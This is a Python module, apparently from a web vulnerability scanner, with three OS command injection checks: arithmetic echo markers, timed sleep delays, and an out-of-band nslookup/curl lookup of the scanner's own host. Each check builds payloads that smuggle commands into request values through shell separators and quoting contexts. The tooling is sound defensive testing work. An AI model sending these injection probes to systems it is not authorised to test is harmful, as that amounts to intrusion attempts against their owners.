"""OS command injection, proved by shell arithmetic, scaled delays or an out-of-band lookup.

``cmdi.echo`` (safe) appends ``;echo <m1>$((a*b))<m2>`` and looks for the *product* between the markers.
The payload holds only the operands, so an echoed payload never matches. One request covers three contexts:
in ``;echo 1 #';echo 2 #";echo 3 #`` exactly the part that fits the surrounding quotes runs and ``#`` turns
the rest into a comment. Tried in turn: ``;``, cmd.exe (``& set /a``), ``|`` and a line break. The same
arithmetic also works in PowerShell. At most 6 requests per point.

``cmdi.time`` (intrusive) sleeps 3 s, then 0, 2 and 0 s. The delay must follow the number. At most 6 requests.

``cmdi.oob`` (needs an out-of-band server) makes the shell look up a host of ours: 3 requests, the engine
reports the hit. The token in the host name is split by a shell escape character, so software that merely
extracts and resolves host names from the request does not cause an interaction.

Commands used: echo, set /a, sleep, Start-Sleep, nslookup and curl to our own host. Nothing reads files,
variables or the environment, and nothing is written.
"""
from __future__ import annotations

import random
import re
import secrets
from typing import Callable

from ..model import Check, CheckInfo
from ..registry import register

MAX_TEXT = 500_000
CONTEXTS = ("unquoted", "single-quoted", "double-quoted")
_GAP = r"(?:\s|<br ?/?>|\\r|\\n){0,6}"       # cmd.exe prints on separate lines; pages turn those into <br> or \n


def _mark() -> str:
    return "".join(secrets.choice("bcdfghjkmnpqrstvwxz") for _ in range(7))


def _sh(sep: str, commands) -> str:
    """Three commands, one per quoting context. ``#`` comments out what follows the one that runs."""
    one, two, three = commands
    return f"{sep}{one} #'{sep}{two} #\"{sep}{three} #"


def _cmd(one: str, two: str) -> str:
    """cmd.exe: unquoted, then inside double quotes (it has no single quotes)."""
    return f"& {one}& rem \"& {two}& rem "


def echo_payload(sep: str, *, evaluate: bool = True) -> tuple:
    """``(suffix, [regex per context])``. ``evaluate=False`` builds the control: same text, no arithmetic."""
    parts, patterns = [], []
    for _ in range(2 if sep == "cmd" else 3):
        a, b, left, right = random.randint(211, 989), random.randint(211, 989), _mark(), _mark()
        if sep == "cmd":
            parts.append(f"echo {left}& " + (f"set /a {a}*{b}" if evaluate else f"echo {a}*{b}") + f"& echo {right}")
        else:
            parts.append(f"echo {left}" + (f"$(({a}*{b}))" if evaluate else f"{a}*{b}") + right)
        patterns.append(f"{left}{_GAP}{a * b}{_GAP}{right}")
    return (_cmd(*parts) if sep == "cmd" else _sh(sep, parts)), patterns


def _hits(patterns, resp) -> list:
    """``(context index, output, ran)``. ``ran`` is False when the shell only expanded ``$((..))`` inside an
    argument that the original command then printed: the word echo still stands in front of it."""
    text = resp.body[:MAX_TEXT] if resp.ok else ""
    return [(i, m[0], text[max(0, m.start() - 5):m.start()] != "echo ")
            for i, m in ((i, re.search(p, text)) for i, p in enumerate(patterns)) if m]


_COMMON = dict(
    severity="critical", cwe="CWE-78", tags=("injection", "cmdi", "rce"), model="commix",
    remediation="Do not build a shell command from input. Call the program directly with an argument list (no shell), "
                "put -- before user values, and check them against an allow-list.",
    references=("https://portswigger.net/web-security/os-command-injection",
                "https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html"))


@register
class CmdiEcho(Check):
    info = CheckInfo("cmdi.echo", "OS command injection", **_COMMON)

    def run_point(self, ctx, point, baseline):
        for sep in (";", "cmd", "|", "\n"):
            if sep == "\n" and point.kind == "header":
                continue                                    # a header value cannot hold a line break
            suffix, patterns = echo_payload(sep)
            if not _hits(patterns, ctx.send(point.append(suffix))):
                continue
            control_suffix, control_patterns = echo_payload(sep, evaluate=False)
            control = point.append(control_suffix)
            if _hits(control_patterns, ctx.send(control)):
                return                                      # something else on the page does the arithmetic
            suffix, patterns = echo_payload(sep)
            request = point.append(suffix)
            resp = ctx.send(request)
            hits = _hits(patterns, resp)
            if not hits:
                return
            index, shown, ran = next((h for h in hits if h[2]), hits[0])
            if ran:
                name = {"\n": "line break", "cmd": "&"}.get(sep, sep)
                context = ("unquoted", "double-quoted")[index] if sep == "cmd" else CONTEXTS[index]
            else:
                name, context = "$( )", "expanded inside the argument"
            yield self.finding(
                url=point.request.url, point=point, request=request, response=resp, confidence="confirmed",
                evidence=f"The response contains {shown}: the shell computed the product. The payload holds only the "
                         f"operands. Two probes with different numbers agree and a control without arithmetic does not.",
                description="The value reaches a command shell. Only echo and arithmetic were run.",
                steps=[control], detail={"shell": "cmd.exe" if sep == "cmd" else "sh (or PowerShell)", "separator": name,
                                         "context": context, "payload": suffix, "output": shown})
            return


@register
class CmdiTime(Check):
    info = CheckInfo("cmdi.time", "OS command injection (time-based)", risk="intrusive", **_COMMON)

    delays = (3, 2)         # seconds; at most 5

    def run_point(self, ctx, point, baseline):
        learned = ctx.baseline(point.request)
        if learned is None:
            return
        usual = max(r.elapsed_ms for r in learned.samples)
        long, short = self.delays
        kinds: tuple = (
            ("; sleep", lambda s: _sh(";", [f"sleep {s}"] * 3)),
            ("| sleep", lambda s: _sh("|", [f"sleep {s}"] * 3)),
            ("& Start-Sleep", lambda s: _cmd(*[f"powershell -NoProfile -Command Start-Sleep {s}"] * 2)))
        for label, build in kinds:
            first = self._timed(ctx, point, build, long)
            if first is None or first[0] < usual + 900 * long:
                continue
            result = self._prove(ctx, point, build, first[0])
            if result:
                request, resp, control, t = result
                yield self.finding(
                    url=point.request.url, point=point, request=request, response=resp, confidence="confirmed",
                    evidence=f"Response time follows the injected delay: sleep {long} -> {t[0]} ms, 0 -> {t[1]} ms, "
                             f"{short} -> {t[2]} ms, 0 -> {t[3]} ms (normal: {usual} ms).",
                    description="The value reaches a command shell. Only a short sleep was run.",
                    steps=[control], detail={"technique": label, "delays_s": [long, 0, short, 0], "elapsed_ms": list(t)})
            return                                          # a slow page: further delays would prove nothing

    @staticmethod
    def _timed(ctx, point, build: Callable, seconds):
        request = point.append(build(seconds))
        resp = ctx.send(request)
        return (resp.elapsed_ms, request, resp) if resp.ok else None

    def _prove(self, ctx, point, build, t_long):
        long, short = self.delays
        zero = self._timed(ctx, point, build, 0)
        if zero is None or t_long - zero[0] < 900 * long:
            return None
        again = self._timed(ctx, point, build, short)
        if again is None or again[0] - zero[0] < 900 * short:
            return None
        last = self._timed(ctx, point, build, 0)
        if last is None:
            return None
        # Seconds waited per second asked. Equal for both delays, also when the command runs more than once.
        rest = (zero[0] + last[0]) / 2
        per_long, per_short = (t_long - rest) / long, (again[0] - rest) / short
        if min(per_long, per_short) < 850 or max(per_long, per_short) > 1.3 * min(per_long, per_short):
            return None
        return again[1], again[2], zero[1], (t_long, zero[0], again[0], last[0])


def split_host(host: str, escape: str) -> str:
    """``abcd.example`` -> ``a\\bcd.example``: a shell drops the escape character, nothing else does."""
    return host[:3] + escape + host[3:]


@register
class CmdiOob(Check):
    info = CheckInfo("cmdi.oob", "Blind OS command injection (out-of-band)", needs_oob=True, **_COMMON)

    def run_point(self, ctx, point, baseline):
        def lookup(host):
            return f"nslookup {split_host(host, chr(92))}||curl -s -m 5 http://{split_host(host, chr(92))}/"

        for label, build in (
                ("; separator", lambda h: _sh(";", [lookup(h)] * 3)),
                ("$( ) substitution", lambda h: f"$({lookup(h)})"),
                ("& separator, cmd.exe", lambda h: _cmd(*["nslookup " + split_host(h, "^")] * 2))):
            finding = self.finding(
                url=point.request.url, point=point, confidence="tentative",
                evidence=f"A lookup command injected with {label} reached our server. The host name in the payload is "
                         "only complete after a shell has removed the escape character.",
                description="The value reaches a command shell. Only a name lookup of our own host was run.",
                detail={"technique": label})
            handle = ctx.oob.new(finding=finding, label=self.info.id)
            if handle is None:
                return ()
            finding.request = point.append(build(handle.host))
            finding.method = finding.request.method
            ctx.send(finding.request)
        return ()                                           # the engine emits the finding when a hit arrives
